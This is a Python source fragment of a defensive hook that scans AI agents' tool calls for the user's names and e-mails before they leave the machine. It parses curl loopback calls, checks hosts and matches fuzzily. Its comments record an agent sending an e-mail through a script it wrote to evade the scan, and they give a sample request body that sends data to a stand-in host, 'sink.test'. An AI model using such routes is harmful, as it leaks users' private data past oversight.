        if end_opts:
            urls.append(tok)
            i += 1
            continue
        if tok == "--":
            end_opts = True
            i += 1
            continue
        if tok.startswith("--"):
            opt, has_eq, val = tok.partition("=")
            if opt in _CURL_LOOPBACK_NO_ARG_LONG and not has_eq:
                i += 1
                continue
            if opt in ("--url", "--proxy") or opt in _CURL_LOOPBACK_VALUE_LONG:
                if not has_eq:
                    if i + 1 >= len(argv):
                        return False
                    val = argv[i + 1]
                    i += 1
                if opt == "--url":
                    urls.append(val)
                elif opt == "--proxy" and val != "":
                    return False
                i += 1
                continue
            return False
        if tok.startswith("-") and tok != "-":
            flags = tok[1:]
            j = 0
            while j < len(flags):
                ch = flags[j]
                if ch in _CURL_LOOPBACK_NO_ARG_SHORT:
                    j += 1
                    continue
                if ch in _CURL_LOOPBACK_VALUE_SHORT:
                    if j + 1 >= len(flags):
                        if i + 1 >= len(argv):
                            return False
                        i += 1
                    break
                return False
            i += 1
            continue
        urls.append(tok)
        i += 1
    return bool(urls) and all(_is_strict_loopback_url(u) for u in urls)


def _own_only_chain(segs: list[str], own_hosts: list[str], raw_joined: str = "", *,
                    allow_loopback_curl: bool = False) -> bool:
    """True when every segment in the scanned shell chain talks only to own hosts, or the entire Bash command is one
    standalone strict loopback `curl` call."""
    joined = "\n".join(segs)
    if len(joined) > FUZZY_MAX:
        return False
    if (allow_loopback_curl and len(segs) == 1 and raw_joined.strip() == segs[0].strip()
            and _is_standalone_loopback_curl(raw_joined)):
        return True
    for seg in segs:
        if _NON_LOGIN_NET.search(seg) or _has_publishes_anywhere(seg):
            return False
        stages = _stages(seg)
        piped = len(stages) > 1
        has_in_redir = "<" in seg
        if not all(_own_only_stage(st, own_hosts, joined, piped=piped, has_in_redir=has_in_redir) for st in stages):
            return False
    return True


def _cut_own_login(text: str, own_hosts: list[str]) -> str:
    """The text without the parts that name the user's own account on the user's own machine: `User` lines of an ssh
    config, `/Users/<name>` paths, and `<name>@host` when every `user@host` in it is a host of the user's. Only
    called once `_own_only_chain` has verified every destination host in the command chain is own."""
    text = _HOME_PATH.sub(" ", _USER_LINE.sub(r"\1", text))
    if all(is_own(m.group(1), own_hosts) for m in _LOGIN.finditer(text)):
        return _LOGIN.sub(lambda m: "@" + m.group(1), text)
    return text


def safe_ignore(ident: Identity) -> list[str]:
    """`ignore` entries that are used. `ignore` only hides name matches (e-mails are always checked on the uncut
    call), and only a literal token: an entry with whitespace or `%`, one that is a piece of a protected form
    ("kowalski", "Jan-Kowalski"), or one that hides the name only in an encoded form (base64, URL encoding) is
    dropped. A token that spells the name out ("blogJanKowalskiSite") is kept."""
    needles = ident.needles()
    forms = [sq for _, _, sq in needles if sq]
    keep = []
    for x in ident.ignore:
        x = str(x)
        sx = squash(x)
        if not sx or "%" in x or any(c.isspace() for c in x.strip()) or any(sx in f for f in forms):
            continue
        if _hits(x, needles) and not any(f in sx for f in forms):
            continue  # it matches only after decoding
        keep.append(x)
    return keep


def _is_local_file_write(tool_name: str, tool_input, joined: str) -> bool:
    """A local file is fine, unless it is code that talks to the network: in the reproduction (2026-10-26) the e-mail
    went out from a script the agent wrote (User-Agent constant) and then ran as `python script.py`, a command that
    shows no data. For an edit, the network code may sit elsewhere in the file, so read it."""
    if tool_name not in FILE_TOOLS:
        return False
    path = str(tool_input.get("file_path") or tool_input.get("path") or "") if isinstance(tool_input, dict) else ""
    suffix = Path(path).suffix.lower()
    if suffix in DOC_SUFFIXES:
        return True  # a note or report that mentions a User-Agent is not code that sends one
    code = joined + "\n" + _file_text(tool_input)
    if suffix in DATA_SUFFIXES:
        return not _DATA_SENDS.search(code)
    return not NETWORK_CODE.search(code) or _local_only(code)


def _name_view(t: str, ident: Identity, cut: re.Pattern | None, own_ok: bool) -> str:
    """The text names are scanned on: without the ignored tokens, and when the entire shell chain talks only to the
    user's own machines, without the user's own account on those machines."""
    if own_ok and len(t) <= FUZZY_MAX:
        t = _cut_own_login(t, ident.own_hosts)
    return cut.sub(" ", t) if cut else t


def scan_tool_call(tool_name: str, tool_input, ident: Identity, strict: bool = False,
                   cwd: str | None = None, *, allow_loopback_curl: bool = False) -> list[Finding]:
    """Findings for one PreToolUse event (Claude Code and Codex send the same tool_name / tool_input shape)."""
    shell = tool_name in SHELL_TOOLS and not strict
    skip = ("description",) if shell else (
        ("file_path", "path", "notebook_path") if tool_name in FILE_TOOLS else ()
    )
    filtered = {k: v for k, v in tool_input.items() if k not in skip} if (skip and isinstance(tool_input, dict)) else tool_input
    texts = strings_of(filtered)  # top-level shell descriptions and local file paths are not sent over the wire
    joined = "\n".join(texts)
    if isinstance(tool_input, dict) and isinstance(tool_input.get("workdir"), str):
        cwd = tool_input["workdir"]  # Codex exec_command runs in its own workdir
    own_ok = False
    if shell:
        # `git config user.email X && curl ...`: the local part of a chain does not send anything
        texts = _network_segments(texts, cwd)
        if not texts:
            return []
        texts = [_strip_local_cloudstorage(t, ident.own_hosts) for t in texts]
        own_ok = _own_only_chain(
            texts, ident.own_hosts, raw_joined=joined,
            allow_loopback_curl=(allow_loopback_curl and tool_name == "Bash"),
        )
    if not strict and _is_local_file_write(tool_name, tool_input, joined):
        return []
    host_ok = bool(ident.allow_hosts) and host_allowed(joined, ident.allow_hosts)
    if host_ok and tool_name not in SHELL_TOOLS:
        if tool_name in FILE_TOOLS:
            # code that names only allowed hosts and builds no other destination (the same proof as for localhost)
            if _only_to(joined + "\n" + _file_text(tool_input), lambda h: _allowed(h, ident.allow_hosts)):
                return []
        elif _one_destination(tool_name, tool_input, ident.allow_hosts):
            return []
        # an allowed URL next to code that builds another one, or a second destination in another field
        # (`{"url": "https://allowed.org", "host": "sink.test", "body": ...}`): scan as if nothing were allowed
        host_ok = False  # (Sol review r3)
    if host_ok:
        # a shell line can name an allowed host and still send elsewhere (pipes, substitutions, git host:path;
        # release review 2026-10-30), so an allowed host in a shell command turns a block into a question
        return [Finding(f.kind + "@host", f.needle, f.where)
                for f in scan_tool_call(tool_name, tool_input, replace(ident, allow_hosts=[]), strict, cwd,
                                        allow_loopback_curl=allow_loopback_curl)]
    needles = ident.needles()
    ignore = safe_ignore(ident)
    cut = re.compile("|".join(re.escape(x) for x in ignore), re.IGNORECASE) if ignore else None

    out, seen = [], set()
    # the repo owner is cut only from shell commands: in an MCP body or a file, `gh ... -R JanKowalski/x` is text
    # that is posted or saved (Astra review r5)
    fcut = forge_cut if tool_name in SHELL_TOOLS else str
    for t in texts:
        found = _hits(t, needles)
        view = fcut(_name_view(t, ident, cut, own_ok))
        if view != t:  # e-mails from the whole call, names without ignored tokens, own hosts and own forge account
            found = [f for f in found if f.kind.startswith("email")] + \
                    [f for f in _hits(view, needles) if not f.kind.startswith("email")]
        for f in found:
            if (f.kind, f.needle) not in seen:
                seen.add((f.kind, f.needle))
                out.append(f)
    if out:
        return out
    for t in texts:
        extra = []
        if ident.fuzzy != "off" and len(t) <= FUZZY_MAX:
            for v in dict.fromkeys(views(fcut(_name_view(t, ident, cut, own_ok)))):  # URL-decoded, base64, "at"
                extra += fuzzy_hits(v, ident.emails, ident.names, ident.first_alone, ident.extra,
                                    ident.derived_names)
        if ident.contact_fields != "off" and len(t) <= FUZZY_MAX:
            extra += contact_hits(t, ident.allow_emails)
        for kind, what in extra:
            if (kind, what) not in seen:
                seen.add((kind, what))
                out.append(Finding(kind, fold(what), t[:80]))
    return out


# findings that are a question for the user (by default), not a hard block
ASK_KINDS = {"name-fuzzy", "surname-fuzzy", "first-fuzzy", "email-fuzzy", "extra-fuzzy", "contact-email"}

